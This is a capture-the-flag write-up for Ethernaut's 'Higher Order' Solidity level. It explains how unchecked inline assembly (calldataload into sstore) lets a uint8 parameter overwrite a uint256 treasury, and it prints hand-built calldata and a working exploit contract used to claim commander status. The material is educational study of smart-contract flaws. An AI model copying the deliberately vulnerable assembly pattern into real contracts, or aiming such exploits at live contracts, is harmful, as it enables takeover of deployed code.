# Ethernaut Level 30 — Higher Order

## Introduction

**Higher Order** is a level of OpenZeppelin's Ethernaut Web3 CTF.

The objective of this level is to become the Commander of the Higher Order by manipulating the contract's `treasury` value.

The vulnerability is in `registerTreasury()`. The function accepts a `uint8` argument, but uses inline assembly to read raw calldata directly and store it in a `uint256` variable.

### What this level teaches

- Writing directly to storage using the `sstore()` opcode.
- Reading raw transaction data using `calldataload()`.
- Understanding ABI-encoded function arguments.
- Constructing custom calldata.
- Making low-level calls using `.call()`.
- Understanding how inline assembly interacts with Solidity types.

---

## Objective

The goal is to become the Commander by satisfying the following condition:

\`\`\`solidity
if (treasury > 255) commander = msg.sender;
\`\`\`

To complete the level, I need to make the `treasury` value greater than `255` and then call `claimLeadership()`.

---

## 1. Inspecting the Higher Order Contract

I first went through the contract to understand how the treasury value was being updated.

The main contract is:

\`\`\`solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.6.12;

contract HigherOrder {
    address public commander;

    uint256 public treasury;

    function registerTreasury(uint8) public {
        assembly {
            sstore(treasury_slot, calldataload(4))
        }
    }

    function claimLeadership() public {
        if (treasury > 255) commander = msg.sender;
        else revert("Only members of the Higher Order can become Commander");
    }
}
\`\`\`

The important function is `registerTreasury()`:

\`\`\`solidity
function registerTreasury(uint8) public {
    assembly {
        sstore(treasury_slot, calldataload(4))
    }
}
\`\`\`

There are two things to notice:

- The function accepts a `uint8` argument.
- The assembly code reads calldata directly using `calldataload(4)`.

A `uint8` normally holds values between `0` and `255`.

However, `treasury` is declared as a `uint256`.

The assembly code does not use the decoded Solidity argument. Instead, it reads the raw 32-byte argument from calldata and writes it directly into storage.

This is the vulnerability.

---

## 2. Understanding `sstore()`

Yul provides direct access to EVM storage through the `sstore()` opcode.

Its syntax is:

\`\`\`solidity
sstore(slot, value)
\`\`\`

It takes two parameters:

- `slot`: The storage slot we want to modify.
- `value`: The value we want to store in that slot.

Each storage slot holds 32 bytes (256 bits).

For example:

\`\`\`solidity
sstore(0, 11)
\`\`\`

This writes the value `11` into storage slot `0`.

### Example implementation

\`\`\`solidity
contract WriteStorage {
    uint256 public x = 11;
    uint256 public y = 22;
    address public owner;

    constructor(address _owner) {
        owner = _owner;
    }

    function sstore_x(uint256 newval) public {
        assembly {
            sstore(x.slot, newval)
        }
    }

    function set_x(uint256 newval) public {
        x = newval;
    }
}
\`\`\`

Both `sstore_x()` and `set_x()` update the value of `x`.

The difference is that `set_x()` uses normal Solidity assignment, while `sstore_x()` directly modifies the storage slot through assembly.

In Higher Order:

\`\`\`solidity
sstore(treasury_slot, calldataload(4))
\`\`\`

- `treasury_slot` identifies the storage slot of `treasury`.
- `calldataload(4)` provides the value to be stored.

---

## 3. Understanding `calldataload(4)`

`calldataload()` is an EVM opcode that reads 32 bytes from a specified position in calldata.

\`\`\`solidity
calldataload(4)
\`\`\`

It reads 32 bytes starting at byte offset `4`.

Why offset `4`?

A normal ABI-encoded function call has this structure:

\`\`\`text
[4 bytes function selector][32 bytes argument]
\`\`\`

The first four bytes contain the function selector.

Therefore, offset `4` points to the beginning of the first argument.

For example, a call to:

\`\`\`solidity
registerTreasury(100);
\`\`\`

has the following structure:

\`\`\`text
[Function Selector: 4 bytes]
[Argument: 32 bytes containing 100]
\`\`\`

The assembly instruction reads the entire 32-byte argument instead of restricting the value to `uint8`.

---

## 4. Identifying the Vulnerability

Look at these two declarations:

\`\`\`solidity
uint256 public treasury;
\`\`\`

\`\`\`solidity
function registerTreasury(uint8) public
\`\`\`

The function expects a `uint8`, whose maximum value is `255`.

But the assembly code reads 32 bytes directly from calldata and stores the result in `treasury`.

Instead of using a normal Solidity function call, I needed to construct the calldata manually to provide a value greater than `255`.

---

## 5. Constructing Custom Calldata

The calldata requires two components:

1. The four-byte function selector.
2. A 32-byte argument containing a value greater than `255`.

The selector for `registerTreasury(uint8)` is:

\`\`\`text
0x211c85ab
\`\`\`

I used the following 32-byte argument:

\`\`\`text
0x0000000000000000000000000000000000000000000000000000000000000aff
\`\`\`

The value at the end is:

\`\`\`text
0x0aff = 2815
\`\`\`

The final calldata becomes:

\`\`\`text
0x211c85ab0000000000000000000000000000000000000000000000000000000000000aff
\`\`\`

Since `2815` is greater than `255`, it satisfies the condition required by `claimLeadership()`.

---

## 6. Building the Exploit Contract

Instead of calling `registerTreasury()` normally, I created an exploit contract that constructs the calldata manually and sends it to the Higher Order contract.

My exploit contract:

\`\`\`solidity
contract exploit {
    HigherOrder order;

    constructor(address _target) public {
        order = HigherOrder(_target);
    }

    function fahh() public {
        bytes memory Calldata = hex"211c85ab0000000000000000000000000000000000000000000000000000000000000aff";

        (bool a,) = address(order).call(Calldata);

        require(a, "Exploit Failed");
    }
}
\`\`\`

### Understanding the exploit

**Step 1 — Create a reference to the target contract**

\`\`\`solidity
HigherOrder order;
\`\`\`

This declares a variable that can interact with the Higher Order contract.

**Step 2 — Connect to the deployed instance**

\`\`\`solidity
constructor(address _target) public {
    order = HigherOrder(_target);
}
\`\`\`

The constructor accepts the address of the deployed Higher Order instance and converts it into a contract reference.

**Step 3 — Prepare the custom calldata**

\`\`\`solidity
bytes memory Calldata = hex"211c85ab0000000000000000000000000000000000000000000000000000000000000aff";
\`\`\`

I store the manually constructed calldata in a `bytes` variable.

It contains the function selector followed by the 32-byte value `2815`.

**Step 4 — Make the low-level call**

\`\`\`solidity
(bool a,) = address(order).call(Calldata);
\`\`\`

I use `.call()` to send the custom calldata directly to the target contract.

The low-level call returns two values:

- `bool a`: Indicates whether the call succeeded.
- The returned data from the target contract.

I only need the success status, so I leave the second value unused.

**Step 5 — Check whether the call succeeded**

\`\`\`solidity
require(a, "Exploit Failed");
\`\`\`

If the call fails, the transaction reverts with `"Exploit Failed"`.

Otherwise, the treasury value has been updated.

---

## 7. Executing the Exploit

After deploying the exploit contract with my Higher Order instance address, I called:

\`\`\`solidity
fahh()
\`\`\`

This executes the low-level call with my custom calldata.

The target contract executes:

\`\`\`solidity
sstore(treasury_slot, calldataload(4))
\`\`\`

It reads `2815` from calldata and stores it in the treasury slot.

The treasury value is now greater than `255`.

---

## 8. Claiming Leadership

After successfully updating the treasury, I called:

\`\`\`solidity
function claimLeadership() public {
    if (treasury > 255) commander = msg.sender;
    else revert("Only members of the Higher Order can become Commander");
}
\`\`\`

Since the treasury value is `2815`, the condition evaluates to `true`.

The contract then executes:

\`\`\`solidity
commander = msg.sender;
\`\`\`

This assigns the caller's address as the Commander.

I called `claimLeadership()` separately from the address I wanted to become Commander.

---

## 9. Completing the Level

Finally, I checked the `commander` value to verify that my address had been assigned.

The treasury was successfully updated to `2815`, and the leadership condition was satisfied.

I then submitted the instance in Ethernaut.

---

## Level 30 — Completed ✅
